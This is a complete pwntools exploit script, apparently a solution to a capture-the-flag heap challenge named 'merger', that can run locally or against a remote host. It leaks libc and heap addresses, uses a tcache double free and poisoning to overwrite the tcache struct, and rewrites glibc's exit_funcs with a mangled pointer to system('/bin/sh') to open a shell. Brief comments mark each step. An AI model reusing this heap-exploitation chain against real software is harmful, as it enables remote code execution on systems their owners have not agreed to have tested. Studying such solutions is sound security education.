from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./merger_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

rol = lambda val, r_bits, max_bits: \
    (val << r_bits%max_bits) & (2**max_bits-1) | \
    ((val & (2**max_bits-1)) >> (max_bits-(r_bits%max_bits)))

def encrypt(v, key):
    return p(rol(v ^ key, 0x11, 64))

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _add(idx, _size, _data):
    _sendline(b'> ', b'1')
    _sendline(b'index: ', str(idx).encode())
    _sendline(b'size: ', str(_size).encode())
    _send(b'data: ', _data)

def _drop(idx):
    _sendline(b'> ', b'2')
    _sendline(b'index: ', str(idx).encode())

def _show(idx):
    _sendline(b'> ', b'3')
    _sendline(b'index: ', str(idx).encode())

def _merge(dst, src):
    _sendline(b'> ', b'4')
    _sendline(b'dst: ', str(dst).encode())
    _sendline(b'src: ', str(src).encode())

def main():
    #Setup legal chunk for double free
    _add(20, 0xe7, b'a' * 0xe7 + b'\n')
    _add(0, 0xf7, b'a' * 0xf7)
    #Filling tcache bin of size 0x100 so that chunk 0 will go to
    #unsorted bin when drop
    for i in range(7):
        _add(2 + i, 0xf7, b'a' * 0xf7)
    for i in range(2 + 7, 1, -1):
        _drop(i)
    _drop(0)
    #Allocate a chunk of size 0xe0 that will be cut from unsorted bin of size 0x100 we created above
    _add(0, 0xd7, b'a' * int(0x116 / 2) + b'\n')
    #Filling tcache bin of size 0xe0 so that chunk 0 will go to
    #unsorted bin when realloc called with size larger than 0xe0
    for i in range(7):
        _add(i + 1, 0xd7, b'a' * 0xd7)
    for i in range(7, 0, -1):
        _drop(i)
    _add(1, 0xf7, b'a' * 0xf7)

    #Merge chunk 0 itself, the size will larger than 0xe0 so realloc will
    #free chunk 0
    _merge(0, 0)
    chall.recvuntil(b'a' * 0x8b)
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x203b20
    log.success(f"Libc: {hex(libc.address)}")

    #Use overlapped unsorted bin chunk and tcache chunk to leak heap
    _add(0, 0xf7, p(libc.address + 0x203b20) * 4 + b'\n')
    _add(1, 0x27, p(libc.address + 0x203b20) * 4 + b'\n')
    _drop(1)
    _show(0)
    _heap = int.from_bytes(chall.recv(5), 'little')
    log.success(f"Heap: {hex(_heap)}")
    #Corrupt the tcache key by merge with other chunk
    _merge(0, 20)
    #Double free and use tcache poison to overwrite tcache struct
    _drop(0)
    _key_address = libc.address - 0x2890
    _add(1, 0x27, p(((_heap << 12) + 0x10) ^ _heap)  * 2 + b'\n')
    _add(0, 0xf7, p(((_heap << 12) + 0x10) ^ _heap) * 4 + b'\n')

    #Setup address for tcache chunk that target to exit_funcs
    payload = p(0x1111111111111111) * 10 + p(libc.address + 0x203b20) * 6
    payload += p(_key_address) + p(libc.address + 0x204fc0) * 5
    payload += b'\n'
    #Overwrite tcache struct
    _add(2, 0xf7, payload)
    #Overwrite exit_funcs key
    _add(0, 0x17, p(0) * 2 + b'\n')
    #Overwrite exit_funcs
    onexit_fun =  p(0) + p(1) + p(4)+ encrypt(libc.sym['system'], 0) + p(next(libc.search(b'/bin/sh\x00')))  +  p(0)
    _add(1, 0x67, onexit_fun + b'\n')

    #Get shell
    _sendline(b'> ', b'1')
    _sendline(b'index: ', str(200).encode())
    check()

if __name__ == "__main__":
    main()
